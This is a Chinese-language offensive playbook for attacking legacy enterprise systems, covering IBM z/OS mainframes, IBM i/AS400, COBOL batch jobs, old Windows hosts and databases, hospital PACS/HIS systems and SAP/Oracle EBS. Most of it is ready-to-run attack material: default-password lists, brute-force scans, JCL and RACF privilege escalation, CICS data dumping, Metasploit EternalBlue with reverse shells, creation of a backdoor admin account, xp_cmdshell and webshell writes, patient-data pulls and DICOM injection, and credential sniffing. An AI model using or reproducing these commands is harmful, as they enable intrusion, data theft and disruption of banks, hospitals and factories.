# LEGACY-PLATFORM · 冷门与企业老系统攻击作战卡（z/OS / IBM i / COBOL 批处理 / 工业医疗遗留）
> 定位：现代边界被碾平之后的深水区——IBM 大型机、AS/400（IBM i）、MVS 批处理、老 Windows/数据库、工控医疗遗留设备。
> 目标：从"看得见端口"走到"拿得到数据"，每节给指纹判据、默认端口与凭据、攻击面坐标、可直接跑的命令。
> 坐标系：TN3270(23/992)、TN5250(23/992)、DRDA(446/447/448)、IBM MQ(1414/1415)、JES-FTP(21)、z/OSMF(443)、Connect:Direct(1364)、CICS TG(2006)

## 0. 端口与指纹速查
| 端口 | 协议/服务 | 判据 | 首选打法 |
| --- | --- | --- | --- |
| 23 | TN3270 / TN5250 | 协商出现 `ff fd 18`/`ff fd 28`；屏幕出 TSO 面板或 `IBM i Sign On` | `nmap --script tn3270-screen` + 终端接入 |
| 992 | 3270/5250 over TLS | `openssl s_client -connect ip:992` 握手成功 | 同上；证书 CN 常带 LPAR 名 |
| 21 | z/OS / IBM i FTP | `220-FTPD1 IBM FTP CS V2R4` / `220-QTCP at ...` | `site filetype=jes`；`QUOTE RCMD` |
| 446/447/448 | DRDA（Db2 z/OS、Db2 for i） | `ibm_db` 或 JDBC 握手成功 | JDBC 弱口令 → `QSYS2.QCMDEXC` |
| 449/8471 | AS Server Mapper / iSeries Access | `nmap -sV` 报 `as-server-map`/`iSeries Access` | 凭据复用打 Client Access |
| 2001 | IBM i Management Central | banner 含 `iSeries` | 老 Navigator 管理接口 |
| 1414/1415 | IBM MQ | PCF 初始数据流含 MQ 魔数 | 未授权队列 → `SYSTEM.ADMIN.COMMAND.QUEUE` |
| 1364 | Connect:Direct (NDM) | 文本 banner | 文件直送，绕过文件审计 |
| 2006/2007 | CICS Transaction Gateway | ECI 请求头 `EYUO` | 任意 CICS 程序 `LINK` |
| 3200/3300/3600/50000 | SAP dispatcher/gateway/msg/Java | `NI_MSG_IO`、`/sap/public/info` | 早期 CVE + `SAPConfigStore` |
| 104/11112 | DICOM（PACS） | `A-ASSOCIATE` PDU | `findscu` 枚举患者 + `storescu` 注入 |
| 445 | 遗留 Windows（XP/2003/7） | SMBv1 dialect 协商通过 | MS08-067 / MS17-010 |

---

# 一、IBM 大型机（z/OS）

## 1. 识别：3270 端口、VTAM 应用、banner
```bash
nmap -sV --version-all -p 23,3270,992,21,1414,446 <ip>          # z/OS telnet 回 TN3270E 协商字节
nmap -p 23 --script tn3270-screen <ip>                          # 抓登录面板文字
nmap -p 992 --script tn3270-screen --script-args tn3270-screen.ssl=true <ip>
nmap -p 23 --script vtam-enum <ip>                              # 枚举 VTAM APPLID（TSO/CICS/IMS）
nmap -p 23 --script vtam-enum --script-args vtam-application='TSO' <ip>
```
判据：原始协商出现 `IAC DO TN3270E (ff fd 28)` 或 `IAC DO TERMINAL-TYPE (ff fd 18)` → 3270 家族；`tn3270-screen` 输出含 `IKJ56700A ENTER USERID` → TSO/E，含 `CESN`/`DFH` → CICS；21 端口 banner 直接给出 z/OS 版本（V1R13/V2R1/V2R4/V3R1）；443 上 `/zosmf/info` 返回 JSON → z/OSMF 存在，另开 REST 打点面。

## 2. 3270 终端接入：x3270 / c3270
```bash
x3270 -model 4 <ip>:3270
x3270 -charset cp037 -trace -tracefile /tmp/3270.trc <ip>:992    # TLS 端口
c3270 <ip> 3270                                                  # SSH 跳板机上用字符版
c3270 -secure <ip> 992
s3270 -script <ip> 3270 <<'EOF'                                   # 脚本化，无人值守
Connect(<ip>:3270)
Wait(3, InputField)
String("IBMUSER"); Tab(); String("SYS1"); Enter()
Wait(5, InputField); Ascii(); Disconnect()
EOF
```
TSO/E 登录面板特征：顶部 `z/OS` logo，中部 `IKJ56700A ENTER USERID -`、`Password ===>`、`Procedure ===>`、`Group ===>`、`Acct Nmbr ===>`；成功后 `IKJ56420I LOGON SUCCESSFUL`，提示符 `READY`。CICS 区是 `CESN`：`User ID ===>`、`Password ===>`，或直接出应用菜单。

## 3. 默认/弱口令与 RACF 配置缺陷
经典账号字典（ADCD / 教学镜像 / 演练环境高命中）：`IBMUSER:IBMUSER`、`IBMUSER:SYS1`、`SYS1:SYS1`、`ADCD:ADCD`、`ADCD1:ADCD1`、`TSOUSER:TSOUSER`、`CICSUSER:CICS`、`USER1:USER1`、`TEST:TEST`、`GUEST:GUEST`。
```bash
nmap -p 23 --script tso-enum <ip>
nmap -p 23 --script tso-brute --script-args userdb=users.txt,passdb=pass.txt <ip>   # 每失败一次 RACF 计数+1
```
登录后第一梯队侦察：
```
LU                       /* LISTUSER 自身，看 SPECIAL/OPERATIONS/AUDITOR */
LU IBMUSER               /* 是否 REVOKE、口令过期、有无 SPECIAL */
SETROPTS LIST            /* 口令规则、CLASSACT、PROTECTED、ERASE */
SEARCH CLASS(FACILITY)   /* 关键：筛 BPX.SUPERUSER / BPX.DAEMON */
RLIST FACILITY BPX.SUPERUSER ALL
RLIST SURROGAT *         /* 谁能以别人身份提交作业 —— 提权最短路径 */
RLIST STARTED *          /* 启动式任务身份，常带高权限 */
LISTGRP *
D PROG,APF               /* 操作员命令：APF 授权库清单（提权靶点） */
```
缺陷清单（按命中率）：`SURROGAT` 里 `*.SUBMIT`/`BPX.SRV.*` 给 `UACC(READ)` → 提交 `USER=IBMUSER` 的 JCL 一步到 SPECIAL；`FACILITY BPX.SUPERUSER` 宽松 → TSO `OMVS` 里 `id` 出 `uid=0`；`SETROPTS NOPASSWORD` → 任意 userid 空口令登录；`SETROPTS NOPROTECTED` + `PROGRAM` 类未启用 → APF 库程序可替换；`SYS1.RACF` 备份可读 → 离线爆破。

## 4. TSO/ISPF 命令注入与 JCL 提交
```
SUBMIT 'HLQ.JCL(MYJOB)'          /* 提交现成 JCL */
SUB                              /* 等价，默认读 userid.JCL 末成员 */
SUBMIT *                         /* 内联 JCL：后续行到 /* 全部当 JCL */
LISTC LEVEL('SYS1'); LISTDS 'SYS1.PARMLIB' MEMBERS
ALLOC FI(OUT) DA('HLQ.NEW.DATA') NEW CATALOG SPACE(1,1) TRK
COPY 'SYS1.PARMLIB(PROGxx)' 'HLQ.STEAL(PROGxx)'
```
内联 JCL 直通执行（拿到 TSO = 任意作业执行）：
```
SUBMIT *
//EVIL    JOB (ACCT),'X',CLASS=A,MSGCLASS=X,USER=IBMUSER,NOTIFY=&SYSUID
//STEP1   EXEC PGM=IEBGENER
//SYSPRINT DD SYSOUT=*
//SYSUT1   DD DSN=HLQ.PAYLOAD,DISP=SHR
//SYSUT2   DD DSN=HLQ.OUTPUT,DISP=(NEW,CATLG)
//SYSIN    DD DUMMY
/*
```
提权四板斧：① **SURROGAT**（`USER=IBMUSER` 的前提，先 `RLIST SURROGAT *` 找宽松项）；② **TESTAUTH** —— `TESTAUTH 'LISTC LEVEL(SYS1)'` 让命令在 APF 授权态执行；③ **APF 库写入** —— `D PROG,APF` 拿库名，`RLIST DATASET <dsn> ALL` 看 `UACC`，对有 `UPDATE` 的 APF 库拷入自制 load module，`SETPROG APF` 或 `CEMT SET PROGRAM(x) NEWCOPY` 后即 SYSTEM 态；④ **TSO 库劫持** —— `ALLOC FI(SYSPROC) DA('ATTACKER.LIB') SHR` 覆盖 `LOGON PROC` 的 `SYSPROC/SYSEXEC`，受害用户下次登录执行攻击者 REXX（受 `IKJTSOxx` 的 `AUTHCMD/AUTHPGM` 约束），无 JCL 痕迹。
批处理 TSO（无需交互终端）：
```jcl
//TSOBATCH JOB (ACCT),'TSO',CLASS=A,MSGCLASS=X
//STEP1    EXEC PGM=IKJEFT01,DYNAMNBR=50
//SYSPROC  DD DSN=HLQ.REXXLIB,DISP=SHR
//SYSTSPRT DD SYSOUT=*
//SYSTSIN  DD *
  LISTC LEVEL('SYS1')
  SUBMIT 'HLQ.JCL(MEMBER)'
  LISTUSER IBMUSER
/*
```
`IKJEFT01`/`IKJEFT1A`/`IKJEFT1B` 差异只在返回码传播，攻击侧用 `IKJEFT01`。USS 侧：`TSO OMVS` 进 shell，`id`、`ls -l /`、`cat /etc/passwd` 全可用。

## 5. CICS 交易：CEMT / CECI 与未授权交易
```
CEMT INQUIRE SYSTEM          /* SEC=YES/NO —— SEC=NO 即无鉴权 */
CEMT INQUIRE TRAN            /* 全部交易及状态 */
CEMT INQUIRE TASK            /* 在跑任务 + 关联 USERID */
CEMT INQUIRE PROGRAM; CEMT INQUIRE FILE
CEMT SET PROGRAM(EVIL) NEWCOPY
CEMT SET FILE(PAYMAST) OPEN
CEMT PERFORM SHUTDOWN        /* DoS：整个 region 掉 */
```
`CECI` 是命令级后门交易（生产忘关 = CICS API 全权限）：
```
CECI ASSIGN USERID                                   /* 当前交易身份 */
CECI LINK PROGRAM('DFH$ARGS')
CECI READ FILE('ACCTFIL') RIDFLD('0000001')
CECI STARTBR FILE('CUSTFIL') RIDFLD('0') GENERIC
CECI READNEXT FILE('CUSTFIL')                        /* 遍历全 VSAM = 拖库 */
CECI WRITEQ TS QUEUE('Q1') FROM(...)                 /* 临时队列传数据 */
CECI SPOOLOPEN OUTPUT USERID('*') NODE('*')          /* 打印队列 = 外带通道 */
CECI START TRANSID('CESN')
```
未授权面：`CECI`/`CEMT`/`CEDF`（调试器可单步任何交易并读写其工作存储）对普通用户 `AVAILABLE`；`CESN` 默认 `CICS`/`CICSUSER`，`SEC=NO` 时任意 1-8 字符 userid 直入；`CECI SPOOLOPEN` + SYSOUT 到外部 NJE 节点是不出网的数据出口；CICS Web 侧 `/cics/` 的 analyzer（`CWXN`+`CPIH`）参数注入；能 `SET PROGRAM NEWCOPY` 等效于在 region 内换代码。

## 6. FTP(21) 与 z/OS 数据集读写（`site filetype=jes`）
```
ftp <ip>
Name: IBMUSER
Password: SYS1
quote site filetype=jes          # 切 JES 接口 —— 这一句就是任意 JCL 执行
put myjob.jcl                    # 直接提交作业，返回 JOB00001
get JOB00001                     # 取作业 spool 输出（SYSPRINT、SQL 结果）
delete JOB00001
quote site filetype=seq          # 切回数据集接口
cd 'SYS1.PARMLIB'; ls; mget PROG*
get 'HLQ.PAYROLL.DATA'
put local.txt 'HLQ.UPLOADED.DATA'
quote site lrecl=80 recfm=fb blksize=8000
quote site filetype=sql          # 走 Db2 接口，直接跑 SQL
```
`quote site` 可用参数：`filetype=JES|SEQ|SQL`、`lrecl`、`recfm`、`blksize`、`primaries`、`secondaries`、`space`、`volser`、`unit`、`mgmtclass`、`dataclass`、`storclass`、`trail`、`xwait`、`chkpt`、`jeslrecl`。`site filetype=jes` + `put` 是最干净的持久化：不出网、不落 shell、审计里只是一次 FTP 上传。FTPS 在 990；`ftp -s:script.txt` 无人值守；匿名 FTP 在 `FTPSERVE` 上偶见。数据集命名 `HLQ.QUAL.QUAL`，成员用 `(MEM)`，单引号包裹保留全名避免被拼上 `userid.` 前缀。

## 7. 已知工具：zarp / mainframe-scan / TSO 批处理脚本
`zarp`：Python 写的 TN3270 侦察/爆破框架，典型形态 `python3 zarp.py <host> --port 3270`，先 `python3 zarp.py --help` 看本地版本参数。`mainframe-scan` 本质是 nmap NSE 集合，实战入口就是 nmap：
```bash
nmap --script-help tso-brute vtam-enum cics-enum      # 先确认本地脚本与参数名
nmap -p 23 --script tn3270-screen,vtam-enum <ip>
nmap -p 23 --script cics-enum --script-args cics-enum.transaction='CEMT' <ip>
nmap -p 23 --script cics-user-brute --script-args userdb=u.txt,passdb=p.txt <ip>
```
```bash
# zowe：REST 面，比 3270 好自动化
npm i -g @zowe/cli
zowe profiles create zosmf-profile prod --host <ip> --port 443 --user IBMUSER --pass SYS1 --reject-unauthorized false
zowe zos-files list data-set "SYS1.**"
zowe zos-files download data-set "SYS1.PARMLIB(PROGxx)"
zowe zos-jobs submit data-set "HLQ.JCL(MYJOB)" --wait
zowe tso issue command "LISTUSER IBMUSER" --account ACCT
```
TSO 批处理脚本模板见第 4 节 `IKJEFT01` JCL；REXX 侧 `ADDRESS TSO "SUBMIT ..."` 串联。

---

# 二、IBM i / AS400

## 8. 识别：449/8471（DRDA）、23（Telnet 5250）、2001（管理）
```bash
nmap -sV -p 21,22,23,25,80,443,446,447,448,449,992,2001,8471,5000 <ip>
nmap -p 23 --script tn3270-screen <ip>      # 5250 屏幕同样能抓出文字
nmap -p 446 --script db2-das-info <ip>
```
判据：23 端口协商后屏幕出 `Sign On` / `User  . . .` / `Password . . .` / `System . . . : Sxxxxx` / `Subsystem . : QINTER` / `Display  . . : DSP01` → IBM i 5250；8471 是 iSeries Access for Windows 老通道；446/447/448 = DRDA，抓包见 `EXCSAT`/`ACCSEC`/`SECCHK`；2001 = Management Central 私有二进制协议。主机名常见 `AS400`、`Sxxxxxxx`。

## 9. 5250 终端：tn5250 连接与登录
```bash
apt install tn5250
tn5250 <ip>:23                        # 交互登录
xt5250 <ip>                           # X11 版，能截屏
tn5250 -u QSECOFR -p QSECOFR <ip>     # 带凭据直接进
tn5250 "env TERM=xterm DEVNAME=DSP01 <ip>"   # 指定设备名，可接管同名活动会话
```
`DEVNAME=` 指定设备名 = 会话劫持面（`DSP01`/`QPADEV0001` 常见）。自动化用 `expect "Sign On"` → `send "QSECOFR\r"` → `expect "Password"` → `send "QSECOFR\r"`。登录后 `===>` 命令行，`GO MAIN` 进菜单，`CALL QCMDEXC` 直接跑 CL。

## 10. 默认账号与默认口令表
`QSECOFR:QSECOFR`、`QSECOFR:PASS`、`QSECOFR:SECURITY`、`QPGMR:QPGMR`、`QSYSOPR:QSYSOPR`、`QUSER:QUSER`、`QSRV:QSRV`、`QSRVBAS:QSRVBAS`、`QDBSHR:QDBSHR`、`QBRMS:QBRMS`、`QTCM:QTCM`、`QSNADS:QSNADS`、`IBM:IBM`、`ADMIN:ADMIN`、`ROOT:ROOT`。
```
DSPSYSVAL SYSVAL(QSECURITY)    /* 10/20/30/40/50，10 与 20 极弱 */
DSPSYSVAL SYSVAL(QPWDLVL)      /* 0/1 = 口令只有前 8/10 位有效 */
DSPSYSVAL SYSVAL(QLMTSECOFR)   /* *NO 时低权限用户可用高权限设备 */
DSPUSRPRF USRPRF(QSECOFR)      /* SPCAUT(*ALLOBJ *SECADM *SAVSYS *JOBCTL) */
WRKUSRPRF USRPRF(*ALL); WRKUSRPRF USRPRF(*NOACT)
DSPUSRPRF USRPRF(*ALL) TYPE(*BASIC) OUTPUT(*OUTFILE) OUTFILE(QTEMP/U)
```
提权坐标：`SPCAUT(*ALLOBJ)` + `*SECADM` = 全系统；`QPGMR`/`QSYSOPR` 常带 `*JOBCTL`（能 `PWRDWNSYS`、能看全部 spool）。

## 11. QCMDEXC 调用、CALL PGM 执行系统命令
```
CALL PGM(QSYS/QCMDEXC) PARM('DSPLIBL' 7)
CALL PGM(QCMDEXC) PARM('CPYF FROMFILE(QGPL/QA) TOFILE(QTEMP/QB) MBROPT(*REPLACE)' 60)
CALL QCMDEXC ('STRQSH CMD(''id; uname -a'')' 30)          /* SQL 过程形式 */
SBMJOB CMD(CALL PGM(QCMDEXC) PARM('DLTLIB FOO' 10)) JOB(EVIL)
STRQSH CMD('/QOpenSys/usr/bin/id')                         /* 直接进 PASE shell */
STRQSH                                                     /* 交互式 QSH */
```
真实路径：**DRDA → CL**（连上 Db2 for i 后 `CALL QSYS2.QCMDEXC('...')`，任何 CL 都能跑，`*ALLOBJ` 或 `*PUBLIC` 宽松时直接过）；**SQL 过程提权**（`CREATE PROCEDURE` + `EXTERNAL NAME` 指向 IFS 里的 C/JAVA 程序，注册后 `CALL` 即执行，7.3+ 需 `*EXTERNAL` 权限，看 `QSYS2.SYSPROCS`）；**`QRW`/别名**（`CREATE ALIAS ... FOR '/tmp/x'` 把 IFS 文件当表读）；**`*JOBCTL`**（`PWRDWNSYS OPTION(*IMMED)` 关机）；**spool**（`WRKSPLF SELECT(*ALL)` 看全系统打印输出，`CPYSPLF` 落成物理文件再读——作业日志里的凭据就来自这里）。

## 12. 数据库访问：jt400 / ibm_db 连 DB2 for i
```bash
java -cp jt400.jar com.ibm.as400.access.CommandCall <host> QSECOFR <pass> "DSPLIBL"
# JDBC URL：jdbc:as400://<host>;naming=sql;errors=full;prompt=false
```
```python
import ibm_db
cs = "DATABASE=S1012345;HOSTNAME=<host>;PORT=446;PROTOCOL=TCPIP;UID=QSECOFR;PWD=<pass>;"
conn = ibm_db.connect(cs, "", "")
```
侦察 SQL（只读即通吃）：
```sql
SELECT AUTHORIZATION_NAME, USER_ID, STATUS, PREVIOUS_SIGNON FROM QSYS2.USER_INFO;
SELECT TABLE_SCHEMA, TABLE_NAME, TABLE_TYPE, NUMBER_ROWS FROM QSYS2.SYSTABLES
 WHERE TABLE_SCHEMA NOT LIKE 'Q%' AND TABLE_TYPE='T' ORDER BY NUMBER_ROWS DESC;
SELECT TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME, DATA_TYPE FROM QSYS2.SYSCOLUMNS;
SELECT * FROM QSYS2.LIBRARY_LIST_INFO;
SELECT * FROM TABLE(QSYS2.IFS_OBJECT_STATISTICS(START_PATH_NAME=>'/',
       SUBTREE_DIRECTORIES=>'*ALL')) LIMIT 200;
SELECT * FROM QSYS2.SYSPROCS WHERE EXTERNAL_LANGUAGE NOT IN ('SQL');
SELECT AUTHORIZATION_NAME, OBJECT_NAME, OBJECT_TYPE, PRIVILEGE_TYPE
  FROM QSYS2.OBJECT_PRIVILEGES WHERE OBJECT_SCHEMA='QGPL';
```
拖库：按 `QSYS2.SYSTABLES` 列表逐表 `SELECT *` 走 JDBC 落 CSV，大表按 `ROW_NUMBER()` 分页。额外面：`QSYS2.SERVICES_INFO` 暴露 REST/SQL 服务及授权；`WRKDDMF`/`CRTDDMF` 的 DDM 文件是跨系统管道；`*SQL` 触发器/存储过程的动态 SQL 拼接 → SQLi 到系统命令。

## 13. IFS 文件读写与 WRKLNK 浏览
```
WRKLNK '/'; WRKLNK OBJ('/home'); WRKLNK OBJ('/QIBM/UserData')
DSPF '/home/user/.profile'; EDTF '/home/user/script.sh'
CPYTOSTMF FROMMBR('/qsys.lib/qgpl.lib/x.file/x.mbr') TOSTMF('/tmp/x') STMFOPT(*REPLACE)
CPYFRMSTMF FROMSTMF('/tmp/payload') TOMBR('/qsys.lib/qgpl.lib/evil.file/e.mbr') MBROPT(*REPLACE)
CHGAUT OBJ('/tmp') USER(ALL) DTAAUT(*RWX)
```
IFS 是最易忽略的数据面：`/QIBM/UserData/` 下 WebSphere/Tomcat 配置（含数据库口令）、`/QOpenSys/etc/passwd`、`/home/*/` 的脚本与 SSH key、`/QIBM/ProdData/` 的产品默认配置。PASE（`/QOpenSys/usr/bin/*`）是 AIX 子集，`ls`/`grep`/`ssh`/`python` 全在。
FTP 侧（IBM i 的 FTP 支持 `QUOTE RCMD`，用 FTP 凭据跑 CL）：
```
quote rcmd ADDLIBLE QSYS
quote rcmd CALL PGM(QSYS/QCMDEXC) PARM('CPYF FROMFILE(QGPL/QA) TOFILE(QTEMP/QB)' 55)
quote rcmd STRQSH CMD('/QOpenSys/usr/bin/id')
get /home/user/.profile
put payload /tmp/payload
```

---

# 三、COBOL / 批处理系统

## 14. COBOL 程序的常见缺陷
- **数值溢出**：`PIC 9(4) COMP` 收到 5 位 → 截断/回绕；`COMP-3` 打包十进制溢出到相邻字段；`ON SIZE ERROR` 未处理等于无检查。
- **字符串截断**：`MOVE LONG-FIELD TO PIC X(10)` 静默截断；`STRING ... ON OVERFLOW` 缺失 → 越界写进下一个 `WORKING-STORAGE` 变量（`NOSSRANGE` 关掉下标范围检查）。
- **文件路径拼接**：`SELECT ... ASSIGN TO WS-DSN` 用动态数据集名 → 输入决定读写哪个数据集；`CALL 'CBL_OPEN_FILE'`/`'CBL_READ_FILE'` 等于任意路径读写。
- **动态 CALL**：`CALL WS-PGM-NAME`，程序名来自屏幕/文件 → 任意程序调用（含 APF 库内的）。
- **`ACCEPT ... FROM SYSIN`** 无长度校验 → 覆盖相邻变量，可构造"改权限标志位"。
- **CICS 侧**：`EXEC CICS RECEIVE MAP` 不判 `MAPFAIL`、`EIBAID` 处理缺失 → 会话状态错乱；`READ UPDATE` 不判 `NOTFND` → 读陈旧记录。
- **循环**：`PERFORM ... VARYING` 计数变量被输入覆盖 → 死循环吃满 region。
- **代码页陷阱**：EBCDIC(CP037)↔ASCII 转换的 `0x5A`/`0x4A` 类映射差异造成校验绕过。
- **`INSPECT ... REPLACING`** 做黑名单时只替换首次出现 → 双写绕过。

## 15. 从 JCL / 作业日志里找凭据与数据路径
```
SDSF            /* 进 SDSF 面板 */
ST              /* 全部作业状态含 OWNER；ST C 只看 CICS 相关 */
LOG             /* 某作业的 JESMSGLG / JESJOBLOG */
?               /* 作业 spool 数据集列表 */
XDC             /* 打印/导出整个 spool（可 bulk 下载） */
SEARCH PASS     /* 在 spool 里搜字符串 */
```
spool 是最肥的凭据矿：`JESJOBLOG` 的 `// SET` 与 `//SYSIN DD *` 常带明文数据库/FTP 口令；`//STEPLIB DD DSN=` 给出程序库，`//SYSPROC DD` 给出 REXX 库（劫持点）；`ICH408I USER(x) GROUP(y) NAME(z) CLASS(FACILITY)` 是 RACF 拒绝记录，直接告出受保护资源与所需权限；`IEC130I`/`IEA995I`/`IEF450I`/`$HASP` 前缀消息还原作业依赖与调度关系。无 SDSF 时用 FTP：`quote site filetype=jes` → `ls` → `get JOBnnnnn`，本地 `grep -aiE 'pass|pwd|user=|uid=|db2|connect'`。

## 16. 老式批处理系统的"以文件为接口"攻击
批处理的信任模型就是文件交接：谁能在约定目录写文件，谁就驱动下游流程。
- **投递恶意输入文件**：定位 `FTP GET`/`NDM` 落地区（`/incoming`、`HLQ.IN.*`、`*.SEQ`），上传字段越界记录 → 下游 COBOL `MOVE` 截断后绕过金额/权限校验。
- **改属性投毒**：`quote site lrecl=... recfm=vb` 让文件按错误格式解析，制造解析器错位。
- **数据集替换**：`DELETE` + `ALLOC` 同名数据集，把合法作业的输入换成攻击者数据（`IDCAMS REPRO`/`IEBGENER` 复制）。
- **`//SYSIN DD DSN=ATTACKER.DATA`**：提交自己的 JCL 把合法程序输入指向攻击者数据集，程序不动、日志干净。
- **`DFSORT`/`ICETOOL` 作外带**：`OUTFIL` 写到指定目标，`SORT ... USING` 拼装数据，配合 `FTP put` 落地。
- **`Connect:Direct`（1364）**：`submit file=...` 向对端推文件，绕过 FTP 审计；`netmap` 里常存对端凭据。
- **打印通道**：`CECI SPOOLOPEN` / `//SYSOUT DD SYSOUT=(A,remote)` 送到外部 NJE 节点，看起来只是"打印"。

## 17. 与周边系统的信任关系
- **FTP/SMB/NFS**：z/OS 的 SMB server（445）把数据集映射成共享目录，`smbclient -L //host` 枚举、`smbclient //host/SYS1 -U IBMUSER` 直取；NFS（2049）挂 z/OS HFS/USS 同理。
- **MQ 队列**：MQ→CICS 桥（`CKTI` 触发器）在队列有消息时自动启动交易，`MQPUT` 一条构造消息 = 在 CICS 里执行指定交易（见 23 节）。
- **Db2 存储过程/触发器**：batch 与在线系统共享表，改一张表即改两个系统逻辑。
- **调度器**：TWS（`maestro`）/Control-M/CA-7 的作业定义是"文件即接口"的高级形态——能改作业定义就能让任意程序以任意用户身份运行。
- **打印服务器 / 终端网关**：DMZ 的 3270 gateway 配置文件里存 LPAR 地址与 RACF 凭据。

---

# 四、工业与医疗老系统

## 18. Windows XP/2003/7 遗留主机
```bash
nmap -p445 --script smb-vuln-ms08-067,smb-vuln-ms17-010,smb-os-discovery <ip>
nmap -p445 --script smb-security-mode,smb2-security-disabled <ip>   # 签名关闭 → NTLM 中继
nmap -sV -p445 --script smb-enum-shares,smb-enum-users <ip>
msfconsole -q -x "use exploit/windows/smb/ms08_067_netapi; set RHOSTS <ip>; \
 set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST <lhost>; run"
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS <ip>; \
 set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST <lhost>; run"
msfconsole -q -x "use exploit/windows/smb/ms17_010_psexec; set RHOSTS <ip>; \
 set SMBUser Administrator; set SMBPass <pass>; run"
```
配套：`smbclient //ip/C$ -U 'DOMAIN/user%pass'` 直读系统盘；MS12-020（`auxiliary/scanner/rdp/ms12_020_check`）；签名关闭时 `ntlmrelayx.py -tf targets.txt -smb2support` 中继到同网段老机；XP 默认简易文件共享，`IPC$` 空会话可枚举。上去后 `net user hacker P@ss /add && net localgroup administrators hacker /add`。

## 19. 老式数据库的已知 RCE
**Oracle 9i（1521）**
```bash
nmap -p1521 --script oracle-tns-version,oracle-sid-brute,oracle-brute <ip>
msf> use auxiliary/scanner/oracle/sid_brute
msf> use auxiliary/admin/oracle/oracle_login
```
```sql
EXEC DBMS_JAVA.RUNJAVA('oracle/aurora/util/Wrapper /bin/sh -c id');
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "x" AS public class x { /* ... */ };
BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name=>'j',job_type=>'EXECUTABLE',
  job_action=>'/bin/sh',number_of_arguments=>2,enabled=>FALSE); END;
```
**SQL Server 2000（1433）**
```bash
msf> use auxiliary/admin/mssql/mssql_exec    # set RHOSTS/USERNAME sa/PASSWORD/CMD 'whoami'
```
```sql
EXEC master..xp_cmdshell 'dir c:\';
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
SELECT * FROM OPENROWSET('SQLOLEDB','server=127.0.0.1;trusted_connection=yes','select 1');
```
**DB2（50000 LUW / 446 z/OS / 446 i）**
```sql
CALL SYSPROC.ADMIN_CMD('EXPORT TO /tmp/dump.del OF DEL SELECT * FROM SYSIBM.SYSTABLES');
CALL SYSPROC.ADMIN_CMD('LOAD FROM /tmp/x.del OF DEL INSERT INTO T');
```
`ADMIN_CMD` 的 EXPORT/IMPORT 即服务端任意文件读写；`LOAD ... MODIFIED BY` 可注入。
**MySQL 4/5**：`SELECT ... INTO OUTFILE '/var/www/shell.php';`、`CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'; SELECT sys_eval('id');`

## 20. 医疗设备（PACS/HIS/LIS）
```bash
echoscu -v <ip> 104
findscu -v -P -k 0008,0052="PATIENT" -k 0010,0010="" -k 0020,000D="" <ip> 104
findscu -P -k 0010,0010="*" -k 0010,0020="*" -k 0008,0060="*" <ip> 11112
storescu -v <ip> 104 payload.dcm        # 向 PACS 注入任意对象
dcmdump payload.dcm                     # 改 tag 构造恶意对象
movescu -k 0008,0052="STUDY" -k 0020,000D="" <ip> 104   # 拉全量影像
```
HIS/LIS 侧（Oracle/MSSQL + 老 Web）：默认口令 `system/manager`、`scott/tiger`、`sa/空`、`sa/sa`、`admin/admin`、`hisc/hisc`、`lis/lis`；未授权接口是检验仪器上传口（ASTM/HL7 over TCP，常见 5000/6000/7000 段）与 LIS 的 `GetReport` WebService。
```bash
curl -s http://<pacs>:8042/patients                                    # Orthanc 默认无鉴权
curl -s -X POST http://<pacs>:8042/tools/find -d '{"Level":"Patient","Query":{}}'
curl -s http://<dcm4chee>:8080/dcm4chee-arc/aets -u admin:admin        # dcm4chee 默认 admin/admin
```
设备本体：大量内嵌 Windows XP/7，出厂口令写手册（`service/service`、`admin/admin`、`root/root`），串口/Telnet 25 的调试口常年在线。

## 21. 制造业 MES/ERP 的老版本
**SAP（3200 dispatcher / 3300 gateway / 3600 message server / 8000 ICM / 50000 Java）**
```bash
nmap -sV -p 3200,3300,3600,8000,50000 <ip>
curl -s "http://<ip>:8000/sap/public/info"                               # 系统 ID、版本、主机名
curl -s "http://<ip>:50000/ctc/servlet/com.sap.ctc.util.ConfigServlet"   # 老 NetWeaver 未授权
curl -s "http://<ip>:8000/sap/bc/gui/sap/its/webgui"                     # ITS/WebGUI 登录面
```
攻击面：`SAPConfigStore` 加密密钥默认 `secstore` → 解密 secure store 里的数据库/系统间凭据；`Invoker`/`ConfigServlet` 未授权是早期 NetWeaver 的经典 RCE 入口；`saposcol`/`SAPHostAgent` 本地接口可滥用做命令执行；RFC 网关（3300）弱口令 `SAP*`/`DDIC`/`EARLYWATCH`（默认 `SUPPORT`/`06071992`）；`SAP Management Console` 未授权部署、`Guided Procedures` 的 `jstart`。
**Oracle EBS（8000/8001，`/OA_HTML/`）**
```bash
curl -s "http://<ip>:8000/OA_HTML/help/US/htm/ieshost.htm"    # 老版本特有页面
sqlplus apps/apps@<ip>:1521/VIS                              # 默认 apps/apps
```
默认口令 `apps/apps`、`sysadmin/sysadmin`、`operations/welcome`、`mfg/welcome`；`FND_WEB_SEC` cookie 伪造、`FNDCPASS` 改密、老 JSP 未授权（`/OA_HTML/jsp/fnd/aoljsp.jsp`）；数据库侧同第 19 节。
**MES/老 ERP**：常见 `.NET 2.0` + SQL Server 2000 + 匿名 SMB 共享的配方目录，`配方/*.csv` 可读写即产线级影响。

---

# 五、协议与中间件

## 22. TN3270/TN5250 的明文传输（抓包即得凭据）
```bash
tcpdump -i eth0 -s0 -A -w tn3270.pcap 'tcp port 23'
tcpdump -i eth0 -s0 -A 'tcp port 23' | strings | tail -200
tshark -r tn3270.pcap -q -z follow,tcp,raw,0
tshark -r tn3270.pcap -T fields -e data.data | xxd -r -p > 3270.bin
iconv -f IBM-037 -t UTF-8 3270.bin -o 3270.utf8 2>/dev/null; grep -iE 'USER|PASS' 3270.utf8
python3 -c "print(open('3270.bin','rb').read().decode('cp037','replace'))" | grep -aiE 'userid|password|logon'
```
